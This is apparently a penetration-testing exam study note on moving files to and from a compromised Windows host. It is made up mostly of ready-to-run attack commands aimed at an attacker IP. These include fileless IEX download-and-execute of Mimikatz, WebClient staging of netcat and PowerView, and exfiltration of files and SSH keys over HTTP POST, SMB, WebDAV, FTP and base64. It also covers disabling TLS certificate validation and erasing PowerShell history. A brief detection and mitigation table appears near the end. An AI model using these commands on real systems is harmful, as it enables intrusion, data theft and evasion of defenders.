# Windows File Transfer Methods — Post-Exploitation Data Exfiltration & Tool Staging
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ FT_HUB]]

> [!TLDR]
> **WHEN:** You need to transfer tools to a compromised Windows target (staging) or extract sensitive data from it (exfiltration).
>
> **FLOW:** ENUMERATE EGRESS → SELECT METHOD (HTTP/S > SMB > FTP > Base64) → TRANSFER → VERIFY HASH → CLEANUP
>
> **PRIMARY CHECKS:** `$PSVersionTable` → `Test-NetConnection` → File size assessment
>
> **GOAL:** Reliably move files across the network while bypassing firewall restrictions, endpoint detection (AV/EDR), and command-line length limitations.

---

## 🎯 OBJECTIVE

Establish a reliable data transfer channel between an attacker-controlled machine and a Windows target. This involves selecting the optimal protocol (HTTP/S, SMB, FTP, WebDAV, or offline Base64) based on network egress rules, file size, and defensive controls, ensuring data integrity via cryptographic hash verification.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Check PowerShell version (determines available cmdlets)
$PSVersionTable.PSVersion

# Test network egress to attacker machine (Port 80, 443, 445, 21)
Test-NetConnection -ComputerName 172.16.5.200 -Port 80
Test-NetConnection -ComputerName 172.16.5.200 -Port 443
Test-NetConnection -ComputerName 172.16.5.200 -Port 445
```

## Manual

### File Size & Constraint Analysis
```powershell
# Check file size before transfer
(Get-Item "C:\path\to\file.ext").length

# Check cmd.exe string length limit (Max 8,191 characters)
# If Base64 string > 8000 chars, avoid pasting into cmd.exe; use PowerShell or file splitting.
```

### Protocol Availability Check
```powershell
# Check if FTP client is available
ftp -?

# Check if BITSAdmin is available (alternative to WebClient)
bitsadmin /?
```

> [!CHECK]  
> **Decision Factors:**
> - **File Size:** < 5KB? Base64 is viable. > 5KB? Use network protocols.
> - **Egress Filtering:** Ports 80/443 are almost always open. 445 (SMB) and 21 (FTP) are frequently blocked outbound.
> - **AV/EDR:** "Fileless" execution (downloading directly to memory via `IEX`) bypasses disk-based AV scanning.

---

# 🧭 02 — DECISION TREE

```text
                     FILE TRANSFER REQUIRED
                          │
                          ▼
                 What is the primary goal?
                    │           │
             Stage Tools      Exfiltrate Data
             (Download)        (Upload)
                    │           │
                    └─────┬─────┘
                          ▼
                 What network egress is allowed?
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
     HTTP/HTTPS     SMB (445)   FTP (21)
        │           │           │
        ▼           ▼           ▼
   PowerShell    impacket-    pyftpdlib
   WebClient     smbserver    + ftp.exe
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
         Is file very    Is HTTP blocked
         small (<5KB)?   but need SMB syntax?
              │           │
             YES          YES
              │           │
              ▼           ▼
         Base64 Encode  WebDAV over HTTP
         / Decode       (wsgidav)
              │           │
              └─────┬─────┘
                    ▼
              VERIFY HASH
                    │
                    ▼
                  CLEANUP
```

---

# 💥 03 — EXPLOITATION (EXECUTION)

## Attack Vector 1 — PowerShell HTTP/HTTPS (Most Reliable)

> [!WHEN]  
> Ports 80 or 443 are open outbound. This is the most universally successful method in enterprise environments.

### DOWNLOAD (Tool Staging)

```powershell
# Method A: WebClient (Fast, works on PS 2.0+)
(New-Object Net.WebClient).DownloadFile('http://172.16.5.200/nc.exe', 'C:\Users\Public\nc.exe')

# Method B: Invoke-WebRequest (PS 3.0+, requires -UseBasicParsing on older systems)
Invoke-WebRequest -Uri 'http://172.16.5.200/PowerView.ps1' -OutFile 'C:\Users\Public\PowerView.ps1' -UseBasicParsing

# Method C: Fileless Execution (No disk write, evades basic AV)
IEX (New-Object Net.WebClient).DownloadString('http://172.16.5.200/Invoke-Mimikatz.ps1')
```

### UPLOAD (Exfiltration)

```powershell
# Attacker setup: python3 -m uploadserver (Listens on port 8000)
# Target execution:
$b64 = [System.Convert]::ToBase64String((Get-Content -Path 'C:\Windows\System32\drivers\etc\hosts' -Encoding Byte))
Invoke-WebRequest -Uri 'http://172.16.5.200:8000/' -Method POST -Body $b64
```

> [!WARNING]  
> **SSL/TLS Errors:** If downloading via HTTPS fails due to certificate validation, bypass it first:
> `[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}`

---

## Attack Vector 2 — SMB (Fast, LAN Only)

> [!WHEN]  
> Operating on an internal network where outbound/inbound TCP 445 is not blocked by host firewalls.

### SETUP (Attacker Machine)

```bash
# Unauthenticated (Legacy/Simple)
sudo impacket-smbserver share -smb2support /tmp/smbshare

# Authenticated (Required for newer Windows 10/11 / Server 2016+ defaults)
sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password test
```

### EXECUTE (Target Machine)

```cmd
# Unauthenticated download
copy \\172.16.5.200\share\nc.exe C:\Users\Public\

# Authenticated mount and copy
net use z: \\172.16.5.200\share /user:test test
copy z:\nc.exe C:\Users\Public\
net use z: /delete
```

---

## Attack Vector 3 — WebDAV (SMB over HTTP)

> [!WHEN]  
> Port 445 (SMB) is blocked by egress filtering, but you want to use native Windows `copy` or `dir` commands without writing custom PowerShell scripts.

### SETUP (Attacker Machine)

```bash
# Install and start WebDAV server on port 80
sudo pip3 install wsgidav cheroot
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp/webdav --auth=anonymous
```

### EXECUTE (Target Machine)

```cmd
# Access the share (DavWWWRoot is the magic keyword for WebDAV root)
dir \\172.16.5.200\DavWWWRoot

# Upload or Download using native copy
copy C:\Users\john\secret.zip \\172.16.5.200\DavWWWRoot\
copy \\172.16.5.200\DavWWWRoot\nc.exe C:\Users\Public\
```

---

## Attack Vector 4 — FTP (Legacy Fallback)

> [!WHEN]  
> HTTP is heavily inspected/blocked, but legacy FTP (Port 21) is permitted.

### SETUP (Attacker Machine)

```bash
# Install and start FTP server with write access
sudo pip3 install pyftpdlib
sudo python3 -m pyftpdlib --port 21 --write
```

### EXECUTE (Target Machine)

```cmd
# Create a script file dynamically
echo open 172.16.5.200 > ftp.txt
echo USER anonymous >> ftp.txt
echo binary >> ftp.txt
echo GET nc.exe >> ftp.txt        :: Use PUT to upload
echo bye >> ftp.txt

# Execute non-interactively
ftp -v -n -s:ftp.txt
```

---

## Attack Vector 5 — Base64 Encode/Decode (Offline / No Network)

> [!WHEN]  
> No network egress is available, or the file is very small (e.g., an SSH key, short script) and under the 8,191-character `cmd.exe` limit.

### DOWNLOAD (Linux to Windows)

```bash
# 1. Attacker: Encode file
cat id_rsa | base64 -w 0; echo
# Copy the output string
```
```powershell
# 2. Target: Decode and write to file
[IO.File]::WriteAllBytes("C:\Users\Public\id_rsa", [Convert]::FromBase64String("LS0tLS1CRU..."))
```

### UPLOAD (Windows to Linux)

```powershell
# 1. Target: Encode file to Base64
[Convert]::ToBase64String((Get-Content -path "C:\Windows\system32\drivers\etc\hosts" -Encoding byte))
# Copy the output string
```
```bash
# 2. Attacker: Decode and save
echo "LS0tLS1CRU..." | base64 -d > hosts
```

---

# 🧪 04 — VERIFICATION

> [!WARNING]  
> **Never execute a transferred binary or script without verifying its integrity.** Corruption during transfer or interception by defensive tools can alter the file.

### Hash Verification

```powershell
# On Windows Target
Get-FileHash C:\Users\Public\nc.exe -Algorithm MD5
# Output: 4e301756a07ded0a2dd6953abf015278
```

```bash
# On Attacker Machine
md5sum nc.exe
# Output: 4e301756a07ded0a2dd6953abf015278  nc.exe
```
> [!SUCCESS]  
> Hashes must match exactly before proceeding with execution.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove all transferred tools, mounted shares, and temporary scripts to maintain operational security and avoid leaving IoCs for defenders.

### Remove Files & Mounts

```powershell
# Delete transferred tools
Remove-Item -Path "C:\Users\Public\nc.exe" -Force
Remove-Item -Path "C:\Users\Public\PowerView.ps1" -Force

# Unmount SMB/WebDAV shares
net use * /delete /y
```

### Clear Execution Traces

```powershell
# Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Clear-History
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WINDOWS FILE TRANSFER
│
├── Need to move file? Check size & egress.
│
├── Port 80/443 open?
│      └── YES → PowerShell WebClient / IWR (Most Reliable)
│
├── Port 445 open (Internal)?
│      └── YES → impacket-smbserver + copy / net use
│
├── Port 445 blocked, but want SMB syntax?
│      └── YES → wsgidav (WebDAV over HTTP) + copy \\IP\DavWWWRoot
│
├── Only Port 21 open?
│      └── YES → pyftpdlib + ftp.exe -s:script.txt
│
├── No network / Tiny file (<5KB)?
│      └── YES → Base64 Encode/Decode (Mind the 8191 char limit!)
│
└── Transfer complete?
       └── YES → Get-FileHash == md5sum → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Test port egress|`Test-NetConnection -ComputerName 172.16.5.25 -Port 80`|
|PS Download File|`(New-Object Net.WebClient).DownloadFile('http://IP/file','C:\file')`|
|PS Fileless Execute|`IEX (New-Object Net.WebClient).DownloadString('http://IP/script.ps1')`|
|Bypass SSL Errors|`[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}`|
|Start SMB Server|`sudo impacket-smbserver share -smb2support /tmp/share -user u -password p`|
|Mount SMB Share|`net use z: \\IP\share /user:u p`|
|Start WebDAV Server|`sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous`|
|Access WebDAV|`dir \\IP\DavWWWRoot`|
|Start FTP Server|`sudo python3 -m pyftpdlib --port 21 --write`|
|Verify Hash (Win)|`Get-FileHash C:\file -Algorithm MD5`|
|Verify Hash (Linux)|`md5sum file`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|PowerShell Downloads|Sysmon Event ID 1 (Process Creation) showing `powershell.exe` with `Net.WebClient` or `IEX`|Enable PowerShell Script Block Logging and AMSI; restrict PowerShell execution policies|
|SMB Exfiltration|Network IDS/IPS detecting outbound SMB (TCP 445) to non-internal IPs|Block outbound TCP 445 at the perimeter firewall; monitor for anomalous internal SMB traffic|
|WebDAV Abuse|Process execution showing `explorer.exe` or `cmd.exe` accessing `\\IP\DavWWWRoot`|Disable the WebDAV Client service (`WebClient`) via Group Policy if not business-required|
|Base64 Obfuscation|Command-line monitoring detecting long Base64 strings passed to `powershell.exe` or `cmd.exe`|Implement command-line length thresholds in EDR; decode and inspect suspicious arguments|
|FTP Usage|Network logs showing outbound FTP (TCP 21) connections|Block outbound FTP; migrate legitimate file transfer needs to SFTP/HTTPS|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The goal is not just to move a file; it is to move a file *reliably* and *undetected*.**
> 
> The most sophisticated exploit is useless if you cannot transfer the payload to the target, or if the transfer corrupts the file and crashes the system.

> [!TLDR]  
> **1. Check egress (`Test-NetConnection`) → 2. Choose protocol (HTTP/S > WebDAV > SMB > FTP > Base64) → 3. Execute transfer → 4. Verify hash (`Get-FileHash`) → 5. Execute payload → 6. Clean up traces.**

> [!WARNING]  
> **Beware the `cmd.exe` 8,191 character limit.** If you are copying and pasting a Base64 string via a restricted web shell or standard command prompt, it will truncate silently, corrupting the file. For anything larger than a few kilobytes, use PowerShell or a network protocol. Always use `-UseBasicParsing` with `Invoke-WebRequest` on older Windows systems to avoid IE configuration hangs.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ FT_HUB]]  ·  Manual home → [[README]]

